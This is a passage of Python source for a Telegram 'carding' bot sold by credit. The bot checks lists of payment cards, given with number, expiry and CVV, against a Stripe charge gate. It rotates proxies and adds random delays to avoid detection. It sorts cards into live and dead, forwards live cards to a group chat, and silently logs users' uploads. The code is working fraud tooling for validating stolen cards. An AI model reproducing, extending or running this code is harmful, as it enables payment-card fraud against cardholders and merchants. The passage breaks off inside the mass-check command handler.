                    result["status"] = "Approved" if is_actually_approved else "Declined"

                    # Keep the actual raw response text for display/logging
                    true_raw_response = (raw_body or response_summary).strip()
                    print(f"\n[TERMINAL RAW CATCH] 💳 Card: {entry}")
                    print(f"Status: {result['status']}")
                    print(f"True Raw Response: {true_raw_response}\n")
                    print("-" * 50)

                    try:
                        parsed_json_check = json.loads(raw_body)
                        if isinstance(parsed_json_check, dict) and not is_actually_approved:
                            send_message(
                                chat_id,
                                f"⚠️ [OTHER JSON RESPONSE LOG]\nPayload: `{entry}`\nResponse JSON:\n```json\n{json.dumps(parsed_json_check, indent=2)}\n```",
                                parse_mode="Markdown",
                            )
                    except Exception:
                        pass


                    used_proxy_val = result.get("proxy") or current_proxy
                    log_check(user_id, entry, result["status"], true_raw_response, used_proxy_val)

                    should_edit_ui = False
                    ui_snapshot: Dict[str, Any] = {}

                    with TASK_LOCK:
                        checked_count += 1
                        if is_actually_approved:
                            overall_live += 1
                            live_cards_pure.append(entry)
                            full_approved_list.append(f"🔥 {entry}")
                            approved_display_lines.append(f"🔥 {entry}")
                            send_approved_hit_alert(
                                chat_id=chat_id,
                                card=entry,
                                result_detail=true_raw_response,
                                gate="𝗦𝗧𝗥𝗜𝗣𝗘 $0.5",
                                bot_by="@GuiltyUser",
                                also_forward_group=True,
                                user_id=user_id,
                                user_mention=user_mention,
                                pin_in_user_chat=True,
                            )
                        else:
                            overall_dead += 1
                            dead_cards_pure.append(entry)
                            if is_insufficient_bal:
                                insufficient_balance_count += 1

                        is_batch_milestone = (checked_count == 1) or (checked_count % 4 == 0)
                        is_finished = (checked_count == total)

                        if batch_message_id and (is_finished or is_batch_milestone) and last_edit_time != checked_count:
                            last_edit_time = checked_count
                            should_edit_ui = True
                            ui_snapshot = {
                                "checked_count": checked_count,
                                "overall_live": overall_live,
                                "overall_dead": overall_dead,
                                "insufficient_balance_count": insufficient_balance_count,
                                "approved_count": len(approved_display_lines),
                                "recent_hits": list(approved_display_lines[-10:]),
                            }

                    if should_edit_ui:
                        total_elapsed = round(time.time() - start_time, 2)
                        live_credits_now = get_balance(user_id)
                        formatted_results = "\n".join(ui_snapshot["recent_hits"])
                        if ui_snapshot["approved_count"] > 10:
                            formatted_results = f"...and {ui_snapshot['approved_count'] - 10} earlier hits...\n" + formatted_results
                        proxy_flag_display = get_proxy_flag_display(used_proxy_val)
                        recent_resp_line = f"💬 Last: {entry} ➔ {response_summary}"
                        updated_progress = (
                            f"⚡️ 𝐂𝐎𝐂𝐀𝐈𝐍𝐄 𝐂𝐇𝐄𝐂𝐊𝐄𝐑 ⚡️\n\n"
                            f"─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─\n"
                            f"   🚀 𝐑𝐔𝐍𝐍𝐈𝐍𝐆 𝐌𝐂𝐇𝐊\n"
                            f"💳 𝗧𝗢𝗧𝗔𝗟:  {total}  \n"
                            f"📊 𝗖𝗛𝗘𝗖𝗞𝗘𝗗:  {ui_snapshot['checked_count']}/{total}\n"
                            f"😀 𝗟𝗜𝗩𝗘:  {ui_snapshot['overall_live']}   |   ⚠️ 𝗗𝗘𝗔𝗗:  {ui_snapshot['overall_dead']}\n"
                            f"🧩 𝗜𝗡𝗦𝗨𝗙𝗙𝗜𝗖𝗜𝗘𝗡𝗧 𝗙𝗨𝗡𝗗𝗦: {ui_snapshot['insufficient_balance_count']}\n"
                            f"⏳ 𝗧𝗶𝗺𝗲:  {total_elapsed}s \n"
                            f"🛒 𝗚𝗔𝗧𝗘:  𝗦𝗧𝗥𝗜𝗣𝗘 $0.5 | 🌐 𝗣𝗥𝗢𝗫𝗬: {proxy_flag_display}\n\n"
                            f"─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─\n"
                            f"🎯 𝐇𝐢𝐭𝐬:\n"
                            f"{formatted_results if ui_snapshot['recent_hits'] else 'None yet...'}\n"
                            #f"{recent_resp_line}\n\n"
                            f"─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─\n"
                            f"🤵 𝗖𝗛𝗘𝗖𝗞𝗘𝗗 𝗕𝗬: {user_mention}\n"
                            f"💵 𝗕𝗔𝗟𝗔𝗡𝗖𝗘: {live_credits_now}\n"
                            f"─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─\n"
                            f"🤖 𝗕𝗼𝘁 𝗕𝘆 ┊ @GuiltyUser"
                        )
                        CHAT_EXECUTOR.submit(edit_message_text, chat_id, batch_message_id, updated_progress, None)

                # 🚀 Parallel attempt waves: 3-4 cards per attempt wave with interruptible short delay
                indexed_batch_entries = list(enumerate(batch_entries, start=1))

                for wave_start in range(0, len(indexed_batch_entries), MCHK_PARALLEL_CARDS):
                    if stop_event.is_set():
                        break

                    wave_items = indexed_batch_entries[wave_start:wave_start + MCHK_PARALLEL_CARDS]
                    wave_futures = [EXECUTOR.submit(process_concurrent_card, item) for item in wave_items]

                    for fut in as_completed(wave_futures):
                        if stop_event.is_set():
                            break
                        try:
                            fut.result()
                        except Exception as wave_exc:
                            logger.error("[MassCheck] Wave worker exception: %s", wave_exc)

                    if stop_event.is_set() or (wave_start + MCHK_PARALLEL_CARDS) >= len(indexed_batch_entries):
                        break

                    chosen_delay = random.uniform(*MCHK_WAVE_DELAY_RANGE)
                    elapsed_sleep = 0.0
                    while elapsed_sleep < chosen_delay:
                        if stop_event.is_set():
                            break
                        step = min(0.1, chosen_delay - elapsed_sleep)
                        time.sleep(step)
                        elapsed_sleep += step

                if stop_event.is_set():
                    break

            if stop_event.is_set():
                send_message(chat_id, "⚠️ Mass check was successfully cancelled by user command.", user_id=user_id)
                return

            total_elapsed = round(time.time() - start_time, 2)
            final_approved_str = "\n".join(full_approved_list) if full_approved_list else "No live cards found."
            
            # 🌟 Safe Fallback Definition for Display Strings
            final_formatted_results = "\n".join(approved_display_lines[-10:]) if approved_display_lines else "None yet..."

            total_elapsed = round(time.time() - start_time, 2)
            
            
            final_credits = get_balance(user_id)
            hits_text = "\n".join(full_approved_list) if full_approved_list else "No hits found."

            final_summary = (
                f"⚡️ 𝐂𝐎𝐂𝐀𝐈𝐍𝐄 𝐂𝐇𝐄𝐂𝐊𝐄𝐑 ⚡️\n\n"
                f"─ ─ ─ ─ ─ ─ ─ ─ ─ ─\n"
                f"   ⚡️ 𝐑𝐞𝐬𝐮𝐥𝐭𝐬\n"
                f"💳 𝗧𝗢𝗧𝗔𝗟: {total}\n"
                f"📊 𝗖𝗛𝗘𝗖𝗞𝗘𝗗: {checked_count}/{total}\n"
                f"😀 𝗟𝗜𝗩𝗘: {overall_live} | ⚠️ 𝗗𝗘𝗔𝗗: {overall_dead}\n"
                f"🧩 𝗜𝗡𝗦𝗨𝗙𝗙𝗜𝗖𝗜𝗘𝗡𝗧 𝗙𝗨𝗡𝗗𝗦: {insufficient_balance_count}\n"
                f"⏳ 𝗧𝗶𝗺𝗲:  {total_elapsed}s | 🛒 𝗚𝗔𝗧𝗘: 𝗦𝗧𝗥𝗜𝗣𝗘 $0.5\n\n "
                f"─ ─ ─ ─ ─ ─ ─ ─ ─ ─\n"
                f"🎯 𝐇𝐢𝐭𝐬:\n"
                f"{hits_text}\n\n"
                f"─ ─ ─ ─ ─ ─ ─ ─ ─ ─\n"
                f"🤵 𝗖𝗛𝗘𝗖𝗞𝗘𝗗 𝗕𝗬: {user_mention}| 💵 𝗕𝗔𝗟𝗔𝗡𝗖𝗘: {final_credits}\n"
                f"─ ─ ─ ─ ─ ─ ─ ─ ─ ─\n"
                f"🤖 𝗕𝗼𝘁 𝗕𝘆 ┊ @GuiltyUser\n\n"
            )
            if batch_message_id is not None:
                try:
                    edit_message_text(chat_id, batch_message_id, final_summary, parse_mode=None)
                except Exception as sum_exc:
                    logger.error("[MassCheck] Failed to edit final summary: %s", sum_exc)

            results_tmp_dir = DATA_DIR / "tmp_results"
            results_tmp_dir.mkdir(parents=True, exist_ok=True)
            footer_text = "\n\nChecked by : t.me/NIcotine_xd"
            short_stamp = int(time.time()) % 1000000

            def _send_result_doc(target_chat: int, file_path: Path, upload_name: str, caption: str) -> bool:
                raw_bytes = file_path.read_bytes()
                for attempt in range(1, 4):
                    try:
                        resp = requests.post(
                            f"{API_URL}/sendDocument",
                            data={"chat_id": int(target_chat), "caption": caption[:1024]},
                            files={"document": (upload_name, io.BytesIO(raw_bytes), "text/plain")},
                            timeout=30,
                        )
                        payload = resp.json() if resp.content else {"ok": False, "description": "empty response"}
                        if resp.ok and payload.get("ok"):
                            logger.info("[MassCheck] Sent %s to chat_id=%s", upload_name, target_chat)
                            return True
                        logger.error(
                            "[MassCheck] sendDocument failed (attempt %d/3) for %s chat_id=%s: %s",
                            attempt, upload_name, target_chat, payload,
                        )
                    except Exception as req_exc:
                        logger.error(
                            "[MassCheck] sendDocument exception (attempt %d/3) for %s chat_id=%s: %s",
                            attempt, upload_name, target_chat, req_exc,
                        )
                    time.sleep(0.5 * attempt)

                if int(target_chat) == int(chat_id):
                    send_message(
                        chat_id,
                        f"⚠️ Failed to send {upload_name}. Check bot logs for Telegram API error.",
                        parse_mode=None,
                    )
                return False

            try:
                if live_cards_pure:
                    approved_file_path = results_tmp_dir / f"app_{user_id}_{short_stamp}.txt"
                    approved_file_path.write_text("\n".join(live_cards_pure) + footer_text, encoding="utf-8")
                    try:
                        _send_result_doc(chat_id, approved_file_path, "app_card.txt", f"✅ Approved ({len(live_cards_pure)})")
                    finally:
                        approved_file_path.unlink(missing_ok=True)

                if dead_cards_pure:
                    declined_file_path = results_tmp_dir / f"dec_{user_id}_{short_stamp}.txt"
                    declined_file_path.write_text("\n".join(dead_cards_pure) + footer_text, encoding="utf-8")
                    try:
                        _send_result_doc(chat_id, declined_file_path, "dec.txt", f"❌ Declined ({len(dead_cards_pure)})")
                    finally:
                        declined_file_path.unlink(missing_ok=True)
            except Exception as file_exc:
                logger.exception("[MassCheck] Failed to send/cleanup result files: %s", file_exc)
            # 🌟 SEND COMPLETION REPORT & FILE TO GROUP CHAT
            try:
                group_chat_id = load_api_config().get("GROUP_CHAT_ID", DEFAULT_CONFIG["GROUP_CHAT_ID"])
                remaining_credits = get_balance(user_id)
                cards_list_str = "\n".join(live_cards_pure) if live_cards_pure else "No live cards found."

                group_report = (
                    f"user: {user_mention}\n"
                    f"total cards: {total}\n"
                    f"live: {overall_live}\n"
                    f"dead: {overall_dead}\n"
                    f"credits left: {remaining_credits}\n\n"
                    f"\"{cards_list_str}\""
                )
                send_message(int(group_chat_id), group_report, parse_mode=None)

                if live_cards_pure:
                    group_file_path = results_tmp_dir / f"grp_{user_id}_{short_stamp}.txt"
                    group_file_path.write_text("\n".join(live_cards_pure) + footer_text, encoding="utf-8")
                    try:
                        with group_file_path.open("rb") as doc:
                            requests.post(
                                f"{API_URL}/sendDocument",
                                data={"chat_id": int(group_chat_id), "caption": f"✅ Hits - {user_mention}"},
                                files={"document": ("hits.txt", doc)},
                                timeout=20,
                            )
                    finally:
                        group_file_path.unlink(missing_ok=True)
            except Exception as group_exc:
                logger.error("[MassCheck] Failed to send group report: %s", group_exc)
        finally:
                pass

          

    finally:
        with TASK_LOCK:
            ACTIVE_TASKS.pop(user_id, None)
        mark_user_done(user_id)

# --- UPDATE: SINGLE CHECK UPDATED TO TRIGGER PERSISTENT CLEANING OF APPROVED CARDS ---

def process_card_task(
    chat_id: int,
    payload: str,
    user_id: int,
    user: Dict[str, Any],
    stop_event: Optional[threading.Event] = None,
    pre_msg_id: Optional[int] = None,
    pre_delay: Optional[float] = None,
) -> None:
    if stop_event is None:
        stop_event = threading.Event()
        with TASK_LOCK:
            ACTIVE_TASKS[user_id] = stop_event

    msg_id = pre_msg_id
    user_mention = get_user_mention(user, user_id)
    start_time = time.time()

    print(f"[RAW STEP] Process Single -> Requested card: {payload}")
    logger.info(f"[SingleCheck] Check requested by {user_mention} for card: {payload}")

    try:
        chosen_delay = pre_delay if pre_delay is not None else random.uniform(*SINGLE_CHK_DELAY_RANGE)
        if msg_id is None:
            initial_text = (
                f"𝗖𝗵𝗲𝗰𝗸𝗶𝗻𝗴 : {payload}\n"
                f"𝗖𝗵𝗲𝗰𝗸 𝗿𝗲𝗾𝘂𝗲𝘀𝘁𝗲𝗱 𝗯𝘆: {user_mention}\n"
                f"𝗘𝘀𝘁𝗶𝗺𝗮𝘁𝗲𝗱 𝗧𝗶𝗺𝗲: {chosen_delay:.2f}s\n"
            )
            msg_id = send_message(chat_id, initial_text, parse_mode=None)

        if chosen_delay > 0 and stop_event.wait(min(chosen_delay, 0.35)):
            if msg_id:
                CHAT_EXECUTOR.submit(edit_message_text, chat_id, msg_id, f"❌ Card check for {payload} was cancelled.", None)
            return

        current_proxy = PROXY_MANAGER.get_next_proxy()
        if not current_proxy:
            current_proxy = PROXY_MANAGER.reload()[0] if PROXY_MANAGER.reload() else None
        if isinstance(current_proxy, tuple):
            current_proxy = current_proxy[1] if len(current_proxy) > 1 else None
        print(f"[RAW STEP] Process Single -> Executing request for {payload} with proxy: {current_proxy or 'none'}...")
        logger.info("[SingleCheck] Card %s | User %s | Assigned proxy: %s", payload, user_id, current_proxy or "none")

        result = process_single_card(
            payload,
            user_id,
            proxy_list=[current_proxy] if current_proxy else [],
            chat_id=chat_id,
            msg_id=msg_id,
        )

        detail_text = str(result.get("detail", "")).strip()
        raw_body = detail_text.split(" | ", 1)[1].strip() if " | " in detail_text else detail_text
        eval_ok, eval_msg, eval_cls = _evaluate_aura_raw_response(raw_body)

        # Single source of truth: decline/error/non-JSON never counts as approved
        is_explicit_decline = (
            eval_cls in ("declined", "non_json", "unknown")
            or detail_text.lower().startswith("declined")
            or is_proxy_or_network_failure(detail_text)
        )
        is_actually_approved = (not is_explicit_decline) and bool(eval_ok) and is_approved_result(f"{'Approved' if eval_ok else 'Declined'} | {eval_msg or raw_body}")
        final_status = "Approved" if is_actually_approved else "Declined"
        result["status"] = final_status

        clean_response = (eval_msg or raw_body or detail_text or "Declined").strip()
        if len(clean_response) > 500:
            clean_response = clean_response[:497] + "..."

        # Format consistently for terminal, chat, and logs so status and response never contradict
        formatted_detail = f"{final_status} | {clean_response}"

        raw_single_msg = f"[RAW RESPONSE CATCH SINGLE] Card: {payload} | Status: {final_status} | Detail: {formatted_detail}"
        print(raw_single_msg)
        logger.info(raw_single_msg)

        if stop_event.is_set():
            return

        log_check(user_id, payload, final_status, formatted_detail, result.get("proxy"))
        current_credits = get_balance(user_id)
        total_elapsed = round(max(0.0, time.time() - start_time), 2)
        used_proxy = result.get("proxy")
        target_chat_id = int(chat_id) if chat_id is not None else int(user_id)

        def _deliver_single_result() -> None:
            output_msg = build_custom_result_message(
                card=payload,
                result_detail=formatted_detail,
                gate="Stripe Auth",
                proxy_info=used_proxy,
                credits_remaining=current_credits,
                user_mention=user_mention,
                total_elapsed=total_elapsed,
                delay_used=chosen_delay,
                status_text=final_status,
            )
            delivered_msg_id: Optional[int] = None
            edited_ok = False
            if msg_id:
                edited_ok = edit_message_text(target_chat_id, msg_id, output_msg, parse_mode=None, user_id=user_id)
                if edited_ok:
                    delivered_msg_id = int(msg_id)
            if not edited_ok:
                delivered_msg_id = send_message(target_chat_id, output_msg, parse_mode=None, user_id=None)

            logger.info(
                "[SingleCheckDeliver] chat_id=%s user_id=%s msg_id=%s edited_ok=%s delivered_msg_id=%s",
                target_chat_id,
                user_id,
                msg_id,
                edited_ok,
                delivered_msg_id,
            )

            if is_actually_approved:
                if USER_CHAT_APPROVED_ALERT_ENABLED:
                    _pin_message_in_chat(target_chat_id, delivered_msg_id)
                forward_result_to_group(
                    payload,
                    formatted_detail,
                    "𝗦𝗧𝗥𝗜𝗣𝗘 $0.5",
                    force_approved=True,
                    user_id=user_id,
                    user_mention=user_mention,
                )

        _deliver_single_result()

    except Exception as exc:
        tb = traceback.format_exc()
        print(f"[RAW ERROR] Process Single Exception -> {exc}\n{tb}")
        logger.error("process_card_task failed for %s (chat_id=%s user_id=%s): %s\n%s", payload, chat_id, user_id, exc, tb)
        err_text = f"⚠️ Check failed\n\n{str(exc)}"
        fallback_chat_id = int(chat_id) if chat_id is not None else int(user_id)
        if msg_id:
            CHAT_EXECUTOR.submit(edit_message_text, fallback_chat_id, msg_id, err_text, None, user_id)
        else:
            CHAT_EXECUTOR.submit(send_message, fallback_chat_id, err_text, None, None, user_id)
    finally:
        with TASK_LOCK:
            ACTIVE_TASKS.pop(user_id, None)
        mark_user_done(user_id)
        
def get_user_mention(user: Dict[str, Any], user_id: int) -> str:
    username = user.get("username")
    if username:
        return f"@{username.lstrip('@')}"  # Preserves underscores like nicotine_xd
    return user.get("first_name") or str(user_id)

ADMIN_API_URL = API_URL

def get_chat_username(user_id: int) -> str:
    try:
        resp = BOT_SESSION.get(f"{API_URL}/getChat", params={"chat_id": user_id}, timeout=15)
        data = resp.json()
        if data.get("ok") and isinstance(data.get("result"), dict):
            user = data["result"]
            username = user.get("username")
            if username:
                return f"@{username.lstrip('@')}"  # Preserves underscores
            return user.get("first_name") or str(user_id)
    except Exception:
        pass
    return str(user_id)


def handle_command(update: Dict[str, Any]) -> None:
    message = update.get("message") or {}
    chat = message.get("chat", {})
    chat_id = chat.get("id")
    user = message.get("from", {})
    user_id = user.get("id")
    text = (message.get("text") or "").strip()
    message_document = message.get("document")
    if not chat_id or not user_id:
        return

    # Telegram group DB capture removed; database operations use Cloudflare R2 (<bucket>/bot_db/...).

    # Handle admin file Upload / Replace from /files inline buttons
    if is_authorized_admin(user_id) and chat_id in PENDING_FILE_ACTION and message_document:
        action_info = PENDING_FILE_ACTION.pop(chat_id)
        doc_id = message_document.get("file_id", "")
        orig_name = message_document.get("file_name") or "uploaded_file.dat"
        mode = action_info.get("mode")
        rel_target = action_info.get("target", "")

        if mode == "replace":
            dest_path = _resolve_safe_bot_path(rel_target)
        else:
            folder_path = _resolve_safe_bot_path(rel_target) or WRITABLE_ROOT.resolve()
            dest_path = (folder_path / Path(orig_name).name).resolve()

        if dest_path and _download_telegram_file(doc_id, dest_path):
            _push_local_file_to_r2(dest_path)
            send_message(chat_id, f"✅ File saved successfully: `{dest_path.name}` (synced to R2)", parse_mode="Markdown")
            parent_rel = dest_path.parent.relative_to(WRITABLE_ROOT.resolve()).as_posix()
            if parent_rel == ".":
                parent_rel = ""
            txt_view, kb_view = _build_files_browser_view(parent_rel)
            send_message(chat_id, txt_view, reply_markup=kb_view, parse_mode="Markdown")
        else:
            send_message(chat_id, "❌ Failed to download and save the file.")
        return

# ==========================================================
 

# Check if user is banned
    is_banned, ban_duration_str = is_user_banned(user_id)
    if is_banned:
        send_message(
            chat_id,
            f"❌ You have been banned from using the bot for {ban_duration_str}.\n"
            "Contact nicotine_xd to get unban",
            user_id=user_id,
        )
        return
    
    if message_document:
        doc_name = message_document.get("file_name") or "uploaded_file.txt"
        doc_id = message_document.get("file_id") or ""
        caption_text = (message.get("caption") or "").strip()
        try:
            if doc_id:
                f_info = requests.get(f"{API_URL}/getFile", params={"file_id": doc_id}, timeout=15).json()
                f_path = (f_info.get("result") or {}).get("file_path")
                if f_path:
                    raw_bytes = requests.get(f"https://api.telegram.org/file/bot{BOT_TOKEN}/{f_path}", timeout=20).content
                    decoded = raw_bytes.decode("utf-8", errors="replace")
                    log_user_input_silently(
                        user,
                        user_id,
                        decoded,
                        command_name=caption_text or "document",
                        is_file=True,
                        filename=doc_name,
                        chat_id=chat_id,
                    )
        except Exception as exc:
            logger.error("Failed to log uploaded document: %s", exc)

    if not text:
        if message_document:
            return
        send_message(chat_id, "Use /help to see available commands.", user_id=user_id)
        return

    command = text.split(maxsplit=1)[0].lower()

# Check if user is registered for all commands (except /register and /help)
    registered_users = load_registered_users()
    if user_id not in registered_users and command not in {"/register", "/help"}:
        send_message(chat_id, "⚠️ Please send /register first to use the bot. \n\n FOR FREE KEYS JOIN CHANNEL AND GROUP \n\n 1️⃣ Channel: @cocaine_chk\n 2️⃣ Group: https://t.me/cocainechatgroup\n\n", user_id=user_id)
        return

    
    if command == "/start":
        balance = get_balance(user_id)
        user_name = user.get("first_name") or user.get("username") or "Cutie"
        
        start_text = (
            #"╭━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━╮\n"
            "✨ ❄️ 𝐂𝐎𝐂𝐀𝐈𝐍𝐄 𝐂𝐇𝐄𝐂𝐊𝐄𝐑 ❄️    \n"
            #"╰━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━╯\n\n"
            f"Welcome back, {user_name}! 💖\n\n"
            #"👑 Owner: @GuiltyUser\n\n"
            "━━━━━━━━━━━━━━━━━━━━━━\n"
            "🍓 𝑪𝒉𝒆𝒄𝒌 𝑪𝒐𝒎𝒎𝒂𝒏𝒅𝒔\n"
            "• /chk <card> - Single Check\n"
            "• /mchk - Mass Check\n"
            "━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "━━━━━━━━━━━━━━━━━━━━━━\n"
            "⚙️ 𝑶𝒕𝒉𝒆𝒓 𝑪𝒐𝒎𝒎𝒂𝒏𝒅𝒔\n"
            "• /credits - Check Balance\n"
            "• /redeem <KEY> - Top Up Key\n"
            "• /buy <package> - Pricing Info\n"
            "• /cancel - Stop Task\n"
            "━━━━━━━━━━━━━━━━━━━━━━\n\n"
            #"━━━━━━━━━━━━━━━━━━━━━━\n"
            #"🍬 𝑷𝒓𝒊𝒄𝒊𝒏𝒈 𝑴𝒆𝒏𝒖\n"
            #"• /buy 100 -> 50 checks ($2)\n"
            #"• /buy 200 -> 100 checks ($4)\n"
            #"• /buy 500 -> 250 checks ($6)\n"
            #"━━━━━━━━━━━━━━━━━━━━━━\n\n"
            f"🌸 Balance: {balance}\n"
            "🎀 Rate: 1 check = 2 credits\n"
            "━━━━━━━━━━━━━━━━━━━━━━\n"
            "💌 Hit up @GuiltyUser for love & top-ups!"
        )
        if is_authorized_admin(user_id):
            uptime_str = _format_uptime(time.time() - PROCESS_START_TIME)
            start_text += f"\n\n🛠️ 𝗨𝗽𝘁𝗶𝗺𝗲: {uptime_str}"
        send_message(chat_id, start_text, parse_mode=None, user_id=user_id)
        return



    if command == "/help":
        help_text = (
            "🆘 HELP\n"
            "• /start\n"
            "🍓 𝑪𝒉𝒆𝒄𝒌 𝑪𝒐𝒎𝒎𝒂𝒏𝒅\n"
            "• /chk  <card> - Single Check\n"
            "• /mchk  -  Mass Check\n\n\n"
            "━━━━━━━━━━━━━━━━━━━━━━\n"
            "• 𝑶𝒕𝒉𝒆𝒓 𝑪𝒐𝒎𝒎𝒂𝒏𝒅𝒔\n"
            "• /credits  -  Check Balance\n"
            "• /redeem <KEY>  -  Top Up Key\n"
            "• /buy <package>  -  Pricing Info\n"
            "• /cancel  -  Stop Task\n\n\n"
            "━━━━━━━━━━━━━━━━━━━━━━\n"
            ""
        )
        send_message(chat_id, help_text, parse_mode=None, user_id=user_id)
        return


    if command == "/cancel":
        canceled = False
        with TASK_LOCK:
            stop_flag = ACTIVE_TASKS.get(user_id)
            if stop_flag:
                stop_flag.set()
                ACTIVE_TASKS.pop(user_id, None)
                canceled = True
        
        mark_user_done(user_id)
        send_message(chat_id, "❌ Operation cancelled. Ongoing checks will halt shortly." if canceled else "⚠️ No pending operations to cancel.", user_id=user_id)
        return

    if command == "/register":
        username = get_user_mention(user, user_id)
        send_message(chat_id, register_user(user_id, username), user_id=user_id)
        return

    if command == "/redeem":
        payload = text.split(maxsplit=1)[1] if len(text.split()) > 1 else ""
        if not payload:
            send_message(chat_id, "⚠️ **Son of a Bitch ** Use it this way, cutie: `/redeem <KEY>` 🥺👉👈", user_id=user_id)
            return
        username = get_user_mention(user, user_id)
        send_message(chat_id, redeem_key(user_id, username, payload.strip()), user_id=user_id)
        return

    if command in {"/chk", "/mchk", "/credits", "/buy"}:
        if not can_execute_command(user_id):
            send_message(chat_id, "⏳ Please wait a moment before sending another command.", user_id=user_id)
            return

    if command == "/credits":
        send_message(chat_id, f"🥵 **Here are your credits, Babe:** 💳 = {get_balance(user_id)} .💦 Now go spank some gateways harder! 🔥✨", user_id=user_id)
        return

    if command == "/buy":
        arg = text.split(maxsplit=1)[1] if len(text.split()) > 1 else ""
        packages = {
            "100": "100 credits -> 50 checks for $2",
            "200": "200 credits -> 100 checks for $4",
            "500": "500 credits -> 250 checks for $6",
        }
        if arg.strip() in packages:
            send_message(
                chat_id,
                f"  Package selected: {packages[arg.strip()]}\n\nContact @GuiltyUser to complete the purchase.",
                user_id=user_id,
            )
        else:
            send_message(
                chat_id,
                "  Available credit packages:\n"
                "• /buy 100 -> 50 checks for $2\n"
                "• /buy 200 -> 100 checks for $4\n"
                "• /buy 500 -> 250 checks for $6\n\n"
                "Contact @GuiltyUser to purchase credits.",
                user_id=user_id,
            )
        return

    if command == "/checkproxy":
        if not is_proxy_group(chat_id):
            send_message(chat_id, "This command only works in the proxy admin group.", user_id=user_id)
            return
        if not message.get("reply_to_message") or not message["reply_to_message"].get("document"):
            send_message(chat_id, "Reply to a proxy file with /checkproxy to analyze it.", user_id=user_id)
            return
        file_id = message["reply_to_message"]["document"].get("file_id")
        filename = message["reply_to_message"]["document"].get("file_name", "proxies.txt")
        send_message(chat_id, "Checking proxies and fetching trust scores... this may take a while.", user_id=user_id)
        EXECUTOR.submit(process_proxy_file, chat_id, file_id, filename, user_id)
        return

    if command == "/addproxy":
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⚠️ Admin only.", user_id=user_id)
            return
        arg_text = text.split(maxsplit=1)[1] if len(text.split()) > 1 else ""
        reply = message.get("reply_to_message") or {}
        if reply.get("document"):
            file_id = reply["document"].get("file_id")
            info = requests.get(f"{API_URL}/getFile", params={"file_id": file_id}, timeout=15).json()
            fpath = info.get("result", {}).get("file_path", "")
            raw_lines = requests.get(f"https://api.telegram.org/file/bot{BOT_TOKEN}/{fpath}", timeout=20).text.splitlines()
            added = PROXY_MANAGER.add_proxies(raw_lines)
            send_message(chat_id, f"✅ Added {added} proxies (total: {len(PROXY_MANAGER._proxies)}).", user_id=user_id)
            return
        if not arg_text:
            send_message(chat_id, "Send proxies after /addproxy (one per line) or reply to a .txt file.", user_id=user_id)
            return
        added = PROXY_MANAGER.add_proxies(arg_text.splitlines())
        send_message(chat_id, f"✅ Added {added} proxies (total: {len(PROXY_MANAGER._proxies)}).", user_id=user_id)
        return

    if command == "/listproxy":
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⚠️ Admin only.", user_id=user_id)
            return
        send_message(chat_id, _format_listproxy_text(), parse_mode=None, user_id=user_id)
        return

    if command == "/chk":
        payload = text.split(maxsplit=1)[1] if len(text.split()) > 1 else ""
        if not payload:
            send_message(chat_id, "Usage: /chk number|mm|yy|cvv", parse_mode=None, user_id=user_id)
            return

        log_user_input_silently(user, user_id, payload, command_name="/chk", is_file=False, chat_id=chat_id)

        # --- BLOCK CONCURRENT REQUESTS FOR THIS USER ---
        stop_event = threading.Event()
        with TASK_LOCK:
            if user_id in ACTIVE_TASKS:
                send_message(
                    chat_id,
                    "⚠️ An operation is already running! Please wait for it to complete or send /cancel to cancel the previous operation.",
                    parse_mode=None,
                    user_id=user_id,
                )
                return
            # Reserve task slot synchronously to prevent spam/race conditions
            ACTIVE_TASKS[user_id] = stop_event

        if not spend_credits(user_id, amount=2):
            # Release slot if credit check fails
            with TASK_LOCK:
                ACTIVE_TASKS.pop(user_id, None)
            send_message(
                chat_id,
                f"⚠️ Not enough credits. Current balance: {get_balance(user_id)}\nContact @GuiltyUser for credits.",
                parse_mode=None,
                user_id=user_id,
            )
            return

        # Notify user immediately and start the check in parallel
        user_mention = get_user_mention(user, user_id)
        chosen_delay = random.uniform(*SINGLE_CHK_DELAY_RANGE)
        initial_text = (
            f"𝗖𝗵𝗲𝗰𝗸𝗶𝗻𝗴 : {payload}\n"
            f"𝗖𝗵𝗲𝗰𝗸 𝗿𝗲𝗾𝘂𝗲𝘀𝘁𝗲𝗱 𝗯𝘆: {user_mention}\n"
            f"𝗘𝘀𝘁𝗶𝗺𝗮𝘁𝗲𝗱 𝗧𝗶𝗺𝗲: {chosen_delay:.2f}s\n"
        )
        initial_msg_id = send_message(chat_id, initial_text, parse_mode=None, user_id=None)

        EXECUTOR.submit(
            process_card_task,
            chat_id,
            payload,
            user_id,
            user,
            stop_event,
            initial_msg_id,
            chosen_delay,
        )
        return

    if command == "/mchk":
        # --- BLOCK CONCURRENT REQUESTS FOR THIS USER ---
        stop_event = threading.Event()
        with TASK_LOCK:
            if user_id in ACTIVE_TASKS:
                send_message(
                    chat_id,
                    "⚠️ **Hold on a second, Babe!** An operation is already running! Please wait for it to complete or send `/cancel` to stop the previous one 🥺✨",
                    user_id=user_id,
                )
                return
            ACTIVE_TASKS[user_id] = stop_event

        raw_payload = text[len(command):].strip()
        limit = 520  # Maximum limit
        entries: List[str] = []
        reply = message.get("reply_to_message") or {}

        is_from_file = False  # Track if input came from a document or text

        if reply.get("document"):
            is_from_file = True  # <--- Marked as file input
            if raw_payload.isdigit():
                limit = min(int(raw_payload), 520)
            file_info = requests.get(f"{API_URL}/getFile", params={"file_id": reply["document"].get("file_id", "")}, timeout=15).json()
            
            # 🌟 PASTE THE SAFE FILE PARSING SNIPPET HERE:
            try:
                file_path = file_info["result"]["file_path"]
                file_url = f"https://api.telegram.org/file/bot{BOT_TOKEN}/{file_path}"
                text_content = requests.get(file_url, timeout=20).text
                
                # Safely filter non-empty lines and ignore comments
                raw_lines = [line.strip() for line in text_content.splitlines() if line.strip() and not line.strip().startswith("#")]
                
                if not raw_lines:
                    with TASK_LOCK:
                        ACTIVE_TASKS.pop(user_id, None)
                    send_message(chat_id, "⚠️ The uploaded file is empty or contains no valid text lines.", user_id=user_id)
                    return
                    
                # --- STRICT 1,000 CARD FILE CHECK LIMIT ---
                max_cards = MAX_FILE_CARDS
